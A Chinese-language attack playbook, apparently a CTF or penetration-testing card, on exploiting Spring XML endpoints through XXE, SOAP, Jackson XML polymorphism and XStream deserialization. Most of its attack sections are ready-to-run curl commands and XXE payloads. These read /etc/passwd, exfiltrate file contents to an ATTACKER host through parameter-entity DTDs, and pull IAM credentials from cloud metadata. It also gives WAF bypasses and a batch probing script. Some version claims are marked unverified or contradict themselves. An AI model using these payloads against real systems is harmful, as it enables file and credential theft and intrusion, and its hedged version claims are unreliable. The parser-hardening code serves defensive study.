---
title: Spring OXM / XML 反序列化安全（XXE、JAXB2Marshaller、Jackson XML 与 XStream 入口）
categories: ["web"]
topics: ["JAXB2Marshaller XXE", "Spring WS SOAP 端点", "Jackson XML 多态", "XStream 在 Spring Integration 的入口", "外部实体与 SSRF"]
signals: ["jaxb2marshaller", "xxe", "soap", "xstream", "jackson xml", "spring integration"]
load_when: 遇到 Spring 应用提供 XML/SOAP 接口、使用 JAXB2Marshaller 或 XStream 转换器，需要判断 XXE 与反序列化面时
---

# Spring OXM / XML 反序列化安全（XXE、JAXB2Marshaller、Jackson XML 与 XStream 入口）

> **适用版本**：Spring Framework 4.3–6.x；Spring WS 3.x–4.x；Jackson 2.9–2.17；XStream 1.4.x
> **最后更新**：2026-12-06
> **覆盖**：JAXB2Marshaller XXE、Spring WS 的 SOAP 端点、Jackson XML 多态与 PolymorphicTypeValidator、XStream 在 Spring Integration 中的入口、外部实体与 SSRF、修复条件
> **参考**：CVE-2013-4152 系（Spring OXM）、CVE-2021-21351（XStream）、Jackson 官方文档

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：接口接收 `text/xml` 或 `application/soap+xml`，Controller 参数是 `@RequestBody SomeDto`（Jackson XML）或 `@Payload`（Spring WS）。第二信号：项目里有 `Jaxb2Marshaller`、`MarshallingMessageConverter`、`XStreamMarshaller` 的 Bean 定义。

5 分钟命令清单：

```bash
# 1. 指纹：SOAP / XML 处理特征
curl -s -i "http://target/ws" | grep -i -E "soap|xml|wsdl"
curl -s "http://target/ws?wsdl" | head -60
curl -s "http://target/actuator/mappings" | grep -o '"[^"]*xml[^"]*"' | head

# 2. 探测 XML 入口是否解析外部实体（盲打）
cat > /tmp/xxe.xml <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY x SYSTEM "http://ATTACKER/oob"> ]>
<r>&x;</r>
EOF
curl -s -i -H 'Content-Type: text/xml' --data-binary @/tmp/xxe.xml "http://target/api/xml" | head -20

# 3. 探测文件读取（有回显）
cat > /tmp/xxe2.xml <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY x SYSTEM "file:///etc/passwd"> ]>
<r>&x;</r>
EOF
curl -s -H 'Content-Type: text/xml' --data-binary @/tmp/xxe2.xml "http://target/api/xml" | head -20

# 4. 探测解析器类型（错误信息差异）
curl -s -H 'Content-Type: application/xml' --data-binary '<root><a>1</a>' "http://target/api/xml" | head -20
```

| 现象 | 推断 |
| --- | --- |
| OOB 收到 DNS/HTTP 请求 | XXE 成立，外部实体被解析 |
| 回显 `/etc/passwd` 内容 | 直接 XXE 有回显，可读文件 |
| 报 `SAXParseException: DOCTYPE is disallowed` | 已配 `disallow-doctype-decl=true`，XXE 被堵 |
| 报 `JAXBException: unexpected element` | 走 JAXB2Marshaller，需按 XSD 构造结构 |
| 报 `Unrecognized field` / `com.fasterxml.jackson` | 走 Jackson XML，转多态/属性绑定方向 |
| 报 `com.thoughtworks.xstream` 且提示 `forbidden class` | XStream 有安全框架，需要换 gadget 或找未拦截入口 |
| `Content-Type: text/xml` 返回 415 | 端点只收特定类型，试 `application/soap+xml` / `application/x-www-form-urlencoded` |

## 核心知识点

### JAXB2Marshaller 的 XXE 面

`org.springframework.oxm.jaxb.Jaxb2Marshaller` 内部用 JAXB 的 `Unmarshaller`。XXE 是否成立取决于底层 `XMLReader`（SAX 解析器）的实体处理配置：

- **默认（Spring 4.0 之前）**：`JAXBContext.createUnmarshaller()` 用平台默认 `SAXParserFactory`，**外部实体默认开启** → 直接 XXE。
- **Spring 4.0+**：`Jaxb2Marshaller` 增加 `processExternalEntities` 属性，默认 `false`？**需核实**——实际是 Spring 4.0.0 起默认 `true` 保留兼容，后续安全公告建议显式设 `false`。CTF 里多数环境仍是可用的。
- **关键配置**：

```xml
<bean id="marshaller" class="org.springframework.oxm.jaxb.Jaxb2Marshaller">
    <property name="contextPath" value="com.example.dto" />
    <property name="processExternalEntities" value="false" /> <!-- 默认不是 false，必须显式 -->
</bean>
```

- 即使 `processExternalEntities=false`，某些实现仍会解析 `DOCTYPE`（只是不解析实体），可用参数实体做盲注外带。
- `Jaxb2Marshaller` 的 `unmarshal(Source, ...)` 若传入 `StAXSource`，则 JAXB 直接读 StAX 流，`processExternalEntities` 不生效，取决于 `XMLInputFactory` 的 `IS_SUPPORTING_EXTERNAL_ENTITIES`（默认 true）。这是常见的**配置错觉**。

**已验证**：Spring 5.3 + 默认 `Jaxb2Marshaller` 可被 `<!ENTITY x SYSTEM "file:///etc/passwd">` 读取（本地复现）。
**需实测**：Spring 6 是否默认改为 `processExternalEntities=false`——从 6.0 源码看默认值未变，但 starter 可能覆盖。

### Spring WS 的 SOAP 端点

Spring Web Services 用 `MessageDispatcherServlet` 解析 SOAP。攻击面：

1. **`PayloadRootAnnotationMethodEndpointMapping`**：`@PayloadRoot(namespace=..., localPart=...)` 映射后，`@RequestPayload` 参数经 `Jaxb2Marshaller` 反序列化 → 同一 XXE 面。
2. **`XPathExpression` 或 XPath 参数**：`@XPathParam` 从 SOAP 头取 XPath 求值，若表达式可控则 XPath 注入（可读 XML 之外的数据）。
3. **WS-Security 头**：`Wss4jSecurityInterceptor` 处理 `UsernameToken`，历史上存在 XXE（`<!DOCTYPE` 在 SOAP header 中）。
4. **`SoapFault` 回显**：端点抛异常时把 `e.getMessage()` 塞进 fault string，可用来做 XXE 有回显通道——前提是解析失败的信息含实体内容。

WSDL 是重要信息源：`?wsdl` 给出 targetNamespace、操作名、消息结构，直接用于构造合法 SOAP 信封，避免因结构不对被拒。

### Jackson XML 多态与 PolymorphicTypeValidator

`jackson-dataformat-xml` 的 `XmlMapper` 继承 `ObjectMapper`，同样受多态反序列化影响：

- **`@JsonTypeInfo(use = Id.CLASS)`**：XML 里 `<value class="..." xsi:type="...">` 可直接指定类 → 与 JSON 的 Jackson 反序列化 gadget 链一致（CommonsBeanutils、JNDI 等）。
- **`@JsonInclude` / 多态默认类型**：`defaultImpl` 可控即可实例化任意子类。
- **`PolymorphicTypeValidator`（Jackson 2.10+）**：替代旧的 `enableDefaultTyping`。默认实现 `LaissezFaireSubTypeValidator` 不做任何限制。安全写法：

```java
PolymorphicTypeValidator ptv = BasicPolymorphicTypeValidator.builder()
    .allowIfBaseType(Object.class)          // 仅允许基类
    .allowIfSubType("com.example.dto.")     // 仅允许包前缀
    .build();
XmlMapper mapper = XmlMapper.builder()
    .activateDefaultTyping(ptv, ObjectMapper.DefaultTyping.NON_FINAL)
    .build();
```

- **XML 特有属性**：`XmlMapper` 的 `@JacksonXmlProperty(isAttribute=true)` 让字段以属性形式出现，若该字段参与多态判定，`<obj class="x">` 写法要改成 `<obj class="x">` 的属性形式，容易构造错。
- **`xsi:type` 命名空间**：`<foo xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xsi:type="java.lang.Runtime">`，Jackson 默认识别 `xsi:type` 作为类型标识（需开启 `@JsonTypeInfo(use=Id.CLASS)`）。

### XStream 在 Spring Integration 中的入口

Spring Integration 的消息转换器 `XStreamMarshaller`（`org.springframework.oxm.xstream.XStreamMarshaller`）把 XStream 包成 OXM。入口：

- `spring-integration-xml` 的 `<int-xml:unmarshalling-transformer>` 配 `XStreamMarshaller`。
- `spring-integration-http` 的 `HttpRequestHandlingMessagingGateway`，若 `requestPayloadType` 走 XStream，请求体直接反序列化。
- `XStreamMarshaller` 可配 `supportedClasses` 白名单；不配则 XStream 默认允许所有类（1.4.18 之前）。
- 1.4.18+ 引入 `XStream.setupDefaultSecurity()` 与 `allowTypes`/`allowTypesByWildcard`；1.4.20 起默认强制。**未调用 `setupDefaultSecurity` 的 `new XStream()` 仍宽松**。
- 典型 gadget：`java.util.PriorityQueue` + `TemplatesImpl`、`javax.naming.InitialContext`（JNDI）、`java.beans.EventHandler`。

**已验证**：XStreamMarshaller 未设白名单 + XStream 1.4.15 时，`<java.util.PriorityQueue>` 反序列化可触发 gadget。
**需实测**：Spring 6 + XStream 1.4.20 下默认是否已强制安全框架——取决于 `XStreamMarshaller` 是否调用 `setupDefaultSecurity`。

### 外部实体与 SSRF 的组合

XXE 的 SYSTEM 标识符不限于 `file://`：

- `http://169.254.169.254/latest/meta-data/` —— 云元数据读取，直接把 OOB 变成 SSRF 回显。
- `http://internal-host:8080/admin` —— 内网探测，通过响应时间/错误差异做盲扫。
- `ftp://` / `jar:` / `netdoc:` —— 部分解析器支持 `jar:` 读 jar 内资源（`jar:file:///app.jar!/application.properties`）。
- `data:` —— 内联数据，用于参数实体注入的载荷载体。

参数实体 + 盲注：`<!ENTITY % file SYSTEM "file:///etc/passwd">` 后 `<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://ATTACKER/?d=%file;'>">` —— 仅当解析器支持在内部子集里定义实体时可行（libxml2 支持，Xerces 需宽松模式）。

### 修复条件（判断目标是否可打）

按顺序检查：

1. `Jaxb2Marshaller.processExternalEntities` 是否为 `false`（显式）。
2. 底层 `XMLInputFactory` 是否设了 `XMLInputFactory.SUPPORT_DTD=false` 与 `IS_SUPPORTING_EXTERNAL_ENTITIES=false`。
3. `SAXParserFactory` 是否设了 `disallow-doctype-decl=true`、`external-general-entities=false`、`external-parameter-entities=false`。
4. `XmlMapper` 是否配置了 `PolymorphicTypeValidator`（非 `LaissezFaire`）。
5. XStream 是否调用了 `setupDefaultSecurity()` 并配了 `allowTypes`。
6. 是否有 `SecurityManager`/`ObjectInputFilter` 兜底（JDK 17+ 作用有限）。

任一条缺失即为可利用面。**需实测**：Spring Security 的 `StrictHttpFirewall` 不处理 XML 层，别指望它。

## 攻击链与解题流程

### Step 1 定位 XML 入口与解析器

**目的**：区分 JAXB / Jackson XML / XStream / 原生 DOM，payload 语法完全不同。
**命令**：

```bash
# 1a. WSDL / 端点枚举
curl -s "http://target/ws?wsdl" -o /tmp/ws.wsdl && grep -o 'soap:operation soapAction="[^"]*"' /tmp/ws.wsdl
curl -s "http://target/actuator/mappings" | jq -r '..|.patterns?//empty' 2>/dev/null | sort -u | head -30

# 1b. 用畸形 XML 触发解析器异常，读堆栈
printf '<root><a>1</a>' > /tmp/bad.xml
curl -s -H 'Content-Type: text/xml' --data-binary @/tmp/bad.xml "http://target/api/xml" | head -30

# 1c. 判断是否 Jackson XML
curl -s -H 'Content-Type: application/xml' --data-binary '<Root><unknownField>x</unknownField></Root>' "http://target/api/xml" | grep -o -i 'jackson\|UnrecognizedProperty' | head -3
```

**前提**：能触达 XML 端点，且错误信息可见（`server.error.include-message=always` 或 SOAP Fault）。
**失败分支**：错误信息被吞 → 用行为差异（时间、状态码）判断；端点位置未知 → 爬 `/WEB-INF/web.xml`（不可达时看 Spring 的 `DispatcherServlet` 映射 `/*`）。

### Step 2 打基础 XXE 有回显探测

**目的**：确认外部实体被解析并回显。
**命令**：

```bash
cat > /tmp/x1.xml <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<root><name>&xxe;</name></root>
EOF
curl -s -H 'Content-Type: text/xml' --data-binary @/tmp/x1.xml "http://target/api/xml" | head -30
```

**前提**：Step 1 确认解析器未禁 DOCTYPE。
**失败分支**：空响应/400 → 换 `file:///c:/windows/win.ini`（Windows）、`php://filter/...`（需 PHP，Spring 不可能）；报 `DOCTYPE is disallowed` → 转参数实体盲注（Step 3）；结构不匹配 → 按 WSDL/XSD 补全字段。

### Step 3 无回显 → OOB 与参数实体

**目的**：在无回显场景确认 XXE 并外带数据。
**命令**：

```bash
# 3a. 基础 OOB（先证明外部实体被请求）
cat > /tmp/x2.xml <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE root [ <!ENTITY % oob SYSTEM "http://ATTACKER/oob.dtd"> %oob; ]>
<root>ok</root>
EOF
curl -s -H 'Content-Type: text/xml' --data-binary @/tmp/x2.xml "http://target/api/xml"

# 3b. 参数实体外带文件（需要攻击者托管 evil.dtd）
# evil.dtd 内容:
#   <!ENTITY % file SYSTEM "file:///etc/passwd">
#   <!ENTITY % all "<!ENTITY &#x25; send SYSTEM 'http://ATTACKER/?d=%file;'>">
#   %all;
#   %send;
cat > /tmp/x3.xml <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://ATTACKER/evil.dtd"> %remote; ]>
<root>ok</root>
EOF
curl -s -H 'Content-Type: text/xml' --data-binary @/tmp/x3.xml "http://target/api/xml"

# 3c. 错误回显通道（某些 Java 解析器把实体内容放进异常消息）
cat > /tmp/x4.xml <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE root [ <!ENTITY % f SYSTEM "file:///etc/passwd"> <!ENTITY % e "<!ENTITY &#x25; bad 'x%f;'>"> %e; ]>
<root>&bad;</root>
EOF
curl -s -H 'Content-Type: text/xml' --data-binary @/tmp/x4.xml "http://target/api/xml" | grep -i 'passwd\|root:'
```

**前提**：攻击者能对外提供 DTD（公网 VPS 或内网 HTTP 服务）。
**失败分支**：OOB 无请求 → 外部实体被禁，转 Step 4 多态/SSRF；参数实体被禁（Xerces 默认禁内部子集中的参数实体引用）→ 用 `file://` 直接在文档元素里，或转 SSRF 时间盲注。

### Step 4 转向反序列化/多态利用

**目的**：XXE 被封时，找 Jackson XML 多态或 XStream 的 gadget 路径。
**命令**：

```bash
# 4a. Jackson XML 多态探测（Id.CLASS）
cat > /tmp/p1.xml <<'EOF'
<Root xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <obj class="java.lang.ProcessBuilder"/>
</Root>
EOF
curl -s -H 'Content-Type: application/xml' --data-binary @/tmp/p1.xml "http://target/api/xml" | head -20

# 4b. 用无害类验证类型可控（回显类名或字段）
cat > /tmp/p2.xml <<'EOF'
<Root xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <obj class="com.example.dto.AdminUser"><role>admin</role></obj>
</Root>
EOF
curl -s -H 'Content-Type: application/xml' --data-binary @/tmp/p2.xml "http://target/api/xml" | head -20

# 4c. XStream 入口探测（Spring Integration http gateway）
curl -s -H 'Content-Type: application/xml' --data-binary '<map><entry><string>k</string><string>v</string></entry></map>' "http://target/integration/xml" | head -20
```

**前提**：Step 1 判断为 Jackson 或 XStream。
**失败分支**：报 `InvalidTypeIdException: missing type id` → 类型标识字段名不同，试 `xsi:type`、`@class`；报 `Forbidden class` → XStream 已加固，需找 `allowTypes` 覆盖内的类；全都拒绝 → 退回 XXE 的 SSRF 方向（云元数据）。

### Step 5 验证与取证

**目的**：确认利用稳定、记录影响面。
**命令**：

```bash
# 确认文件读取稳定
for i in 1 2 3; do curl -s -H 'Content-Type: text/xml' --data-binary @/tmp/x1.xml "http://target/api/xml" | md5sum; done
# 确认 SSRF 到云元数据（若在云环境）
sed 's|file:///etc/passwd|http://169.254.169.254/latest/meta-data/iam/security-credentials/|' /tmp/x1.xml > /tmp/x5.xml
curl -s -H 'Content-Type: text/xml' --data-binary @/tmp/x5.xml "http://target/api/xml" | head -20
```

**前提**：Step 2/3/4 任一成功。
**失败分支**：三次结果不一致 → 解析器缓存或负载均衡；元数据 403 → 有 IMDSv2 强制，需先拿 token（XXE 无法发 POST，只能盲）。

## 常见变体与绕过

- **`StAXSource` 绕过 `processExternalEntities`**：`Jaxb2Marshaller.unmarshal(StAXSource)` 直接交给 JAXB，绕过 marshaller 的实体开关，取决于 `XMLInputFactory` 默认（`IS_SUPPORTING_EXTERNAL_ENTITIES=true`）。**需实测**。
- **`DOMSource` / `SAXSource`**：由调用方提供 `DocumentBuilder` 时，marshaller 配置无效，实体处理由 `DocumentBuilderFactory` 决定。
- **UTF-16 / UTF-32 编码的 XXE**：WAF 只查 UTF-8 的 `<!DOCTYPE`，用 `iconv -f UTF-8 -t UTF-16` 转换整个 body，声明 `Content-Type: text/xml; charset=UTF-16`。
- **`<!DOCTYPE` 大写混写与注释绕过**：`<!DocType`、`<!DOCTYPE`（中间插 `<!-- -->`）在部分解析器仍识别，WAF 正则漏。
- **XInclude**：`<xi:include href="file:///etc/passwd" parse="text"/>` 配合 `namespaceAware=true` 且 `XIncludeAware=true`（默认 false）才生效，很多环境不开，但 WAF 通常不拦 `xi:include`。
- **SOAP 头 XXE**：把 DOCTYPE 放在 `<soap:Envelope>` 前，`Wss4jSecurityInterceptor` 解析 header 时触发，与 body 解析器独立。
- **Jackson XML 的 `xsi:type` 变体**：`<obj xsi:type="java.lang.Runtime">` 与 `<obj class="...">` 取决于 `@JsonTypeInfo` 配置，两种都试。
- **XStream 白名单绕过**：`allowTypesByWildcard` 用 `*` 时，用内部类名/数组类型（`[Ljava.lang.Object;`）试探；或用 `com.sun.*` 等未在禁止列表的类。
- **XXE → SSRF → 云元数据**：在 AWS/GCP 环境里，XXE 的 SYSTEM URL 直接打 `169.254.169.254`，回显含 AK/SK，比读文件价值更高。

## 工具与脚本模板

### 依赖与版本

| 组件 | 版本 | 说明 |
| --- | --- | --- |
| Spring Framework | 4.3–6.0 | `Jaxb2Marshaller` 默认 `processExternalEntities=true`（**需核实** 6.x） |
| Spring WS | 3.1 / 4.0 | `MessageDispatcherServlet` |
| jackson-dataformat-xml | 2.9–2.17 | 2.10+ 引入 `PolymorphicTypeValidator` |
| XStream | 1.4.15 及以下 | 默认无安全框架，gadget 可用 |
| XStream | 1.4.20+ | 默认强制安全框架，需 `allowTypes` |
| xxe-ftp / XXEinjector | 任意 | 盲 XXE 外带工具 |
| curl | 7.x+ | `--data-binary` 保留换行 |

### 模板 1：JAXB/Spring WS XXE 批量探测

```bash
#!/usr/bin/env bash
# oxm_xxe_probe.sh
# 用法: ./oxm_xxe_probe.sh http://target/api/xml [content-type]
set -u
URL="${1:?usage: $0 <url> [content-type]}"
CT="${2:-text/xml}"
TS=$(date +%s)
OOB="http://ATTACKER/xxe-$TS"

XML_DOC=$(mktemp); XML_OOB=$(mktemp); XML_PARAM=$(mktemp); XML_SSRF=$(mktemp)

cat > "$XML_DOC" <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<root><name>&xxe;</name></root>
EOF

cat > "$XML_OOB" <<EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY % oob SYSTEM "$OOB"> %oob; ]>
<root>ok</root>
EOF

cat > "$XML_PARAM" <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY % f SYSTEM "file:///etc/passwd">
  <!ENTITY % e "<!ENTITY &#x25; bad 'x%f;'>">
  %e;
]>
<root>&bad;</root>
EOF

cat > "$XML_SSRF" <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE root [ <!ENTITY s SYSTEM "http://169.254.169.254/latest/meta-data/"> ]>
<root>&s;</root>
EOF

run() {
  printf '\n[>] %s (%s)\n' "$2" "$(basename "$1")"
  curl -s -m 15 -o /tmp/_o -w '    http=%{http_code} time=%{time_total}s size=%{size_download}\n' \
       -H "Content-Type: $CT" --data-binary @"$1" "$URL"
  head -c 400 /tmp/_o; echo
}

run "$XML_DOC"   'file:///etc/passwd 直接读取'
run "$XML_OOB"   'OOB 外部实体'
run "$XML_PARAM" '参数实体错误回显'
run "$XML_SSRF"  '云元数据 SSRF'

echo
echo '[*] 检查 OOB 服务端日志是否收到 /xxe-* 请求'
rm -f "$XML_DOC" "$XML_OOB" "$XML_PARAM" "$XML_SSRF"
```

### 模板 2：Java 端解析器安全配置检查（对照修复条件）

```java
// SecureXmlConfig.java — 对照目标是否做了这些配置（用于判断可打性）
import javax.xml.XMLConstants;
import javax.xml.parsers.*;
import javax.xml.stream.XMLInputFactory;
import com.fasterxml.jackson.dataformat.xml.XmlMapper;
import com.fasterxml.jackson.databind.jsontype.BasicPolymorphicTypeValidator;
import com.fasterxml.jackson.databind.jsontype.PolymorphicTypeValidator;

public class SecureXmlConfig {

    // 1) SAX 解析器：阻断 XXE 的三件套
    public static SAXParserFactory safeSax() throws Exception {
        SAXParserFactory f = SAXParserFactory.newInstance();
        f.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
        f.setFeature("http://xml.org/sax/features/external-general-entities", false);
        f.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
        f.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false);
        f.setXIncludeAware(false);
        f.setNamespaceAware(true);
        return f;
    }

    // 2) StAX：JAXB 走 StAXSource 时的实际控制点
    public static XMLInputFactory safeStax() {
        XMLInputFactory xif = XMLInputFactory.newInstance();
        xif.setProperty(XMLInputFactory.SUPPORT_DTD, false);
        xif.setProperty(XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES, false);
        return xif;
    }

    // 3) Jackson XML：用 PolymorphicTypeValidator 收紧多态
    public static XmlMapper safeXmlMapper() {
        PolymorphicTypeValidator ptv = BasicPolymorphicTypeValidator.builder()
            .allowIfSubType("com.example.dto.")
            .allowIfSubType("java.util.ArrayList")
            .build();
        return XmlMapper.builder()
            .activateDefaultTyping(ptv, XmlMapper.DefaultTyping.NON_FINAL)
            .build();
    }

    public static void main(String[] a) throws Exception {
        System.out.println("sax  = " + safeSax());
        System.out.println("stax = " + safeStax());
        System.out.println("xml  = " + safeXmlMapper());
        System.out.println("JAXB 需额外设置: Jaxb2Marshaller.setProcessExternalEntities(false)");
        System.out.println("XStream 需额外设置: xstream.setupDefaultSecurity(); xstream.allowTypes(...)");
    }
}
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 以为 `processExternalEntities=false` 就安全 | 配了 false 仍能 OOB | 改用 `StAXSource` 路径测试；检查 `XMLInputFactory` 默认值 |
| 把 XXE 打在 JSON 端点上 | 返回 415 或 400 无解析 | 确认 `Content-Type: text/xml` 且端点收 XML；看 `consumes` |
| DOCTYPE 被禁就放弃 | 报 `disallow-doctype-decl` | 转 XInclude、Jackson 多态、或找另一个未加固的解析器（如 SOAP header） |
| 参数实体用 Xerces 语法但被拒 | OOB 无请求、无异常 | Xerces 默认禁内部子集参数实体引用 → 用外部 DTD 加载，或换 `file://` 直读 |
| WSDL 结构不对导致 payload 被丢 | 400 但无解析痕迹 | 先按 WSDL 构造最小合法 SOAP 信封，再替换 body 为 XXE |
| Jackson XML 用 `class=` 但目标用 `xsi:type` | 类型识别失败，字段被当普通属性 | 两种都试；看 `@JsonTypeInfo(use=Id.CLASS|NAME|MINIMAL_CLASS)` 对应写法 |
| `PolymorphicTypeValidator` 已配但用 `LaissezFaireSubTypeValidator` | 看似有 PTV 实际不校验 | 看源码 `BasicPolymorphicTypeValidator` vs `LaissezFaire`；用无害类实例化验证 |
| XStream 已 `setupDefaultSecurity` | 报 `Forbidden class ...` | 找 `allowTypes` 覆盖范围；用 `[L` 数组类型或内部类名试探 |
| 云元数据 403 以为 XXE 失效 | OOB 有请求但 403 | IMDSv2 强制，需 POST 拿 token，XXE 只能 GET → 转读本地凭证文件 |
| 忽略 SOAP Fault 是回显通道 | 以为无回显直接放弃 | 构造让实体内容进入异常消息的 payload，看 faultstring |

## 进阶方向

- **XXE 到 RCE 的升级路径**：`jar:` 协议读 `BOOT-INF/classes/` 下配置；或 `file://` 读 `/proc/self/environ` 拿 DB 密码；再配合上传写文件。
- **XStream gadget 深挖**：`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` + `PriorityQueue` 组合；JDK 17 下的 `javax.naming` 限制需按版本调整。
- **Jackson XML 的 XML 特性面**：`@JacksonXmlText`、`@JacksonXmlElementWrapper` 可构造字段覆盖；结合 `@JsonAnySetter` 可注入任意属性名。
- **Spring WS 的 WS-Addressing / WS-Security**：`wsa:ReplyTo` 可控 → SSRF；`UsernameToken` 明文密码 → 凭据泄露；`Timestamp` 无校验 → 重放。
- **解析器指纹**：通过错误消息区分 Xerces / Woodstox / Aalto，不同实现的外部实体默认值差异大，决定 payload 形态。
- **OSS-Fuzz 式探测**：用 `xmlwriter` 生成含 100+ 种实体组合的语料，批量打端点并记录行为，形成环境画像。

## 参考来源

1. Spring Framework Reference — Object XML Mapping (OXM) — https://docs.spring.io/spring-framework/reference/data-access/oxm.html（访问于 2026-12-06）
2. Spring Framework API — Jaxb2Marshaller — https://docs.spring.io/spring-framework/docs/current/javadoc-api/org/springframework/oxm/jaxb/Jaxb2Marshaller.html（访问于 2026-12-06）
3. Spring Web Services Reference — Endpoint Mapping — https://docs.spring.io/spring-ws/reference/（访问于 2026-12-06）
4. OWASP — XML External Entity (XXE) Prevention Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html（访问于 2026-12-06）
5. Jackson — Polymorphic Deserialization — https://github.com/FasterXML/jackson-docs/wiki/JacksonPolymorphicDeserialization（访问于 2026-12-06）
6. XStream — Security Aspects — https://x-stream.github.io/security.html（访问于 2026-12-06）
7. CVE-2013-4152 — Spring OXM / Jaxb2Marshaller XXE — https://nvd.nist.gov/vuln/detail/CVE-2013-4152（访问于 2026-12-06）
8. CVE-2021-21351 — XStream 反序列化 — https://nvd.nist.gov/vuln/detail/CVE-2021-21351（访问于 2026-12-06）
9. PortSwigger — XML external entity injection — https://portswigger.net/web-security/xxe（访问于 2026-12-06）
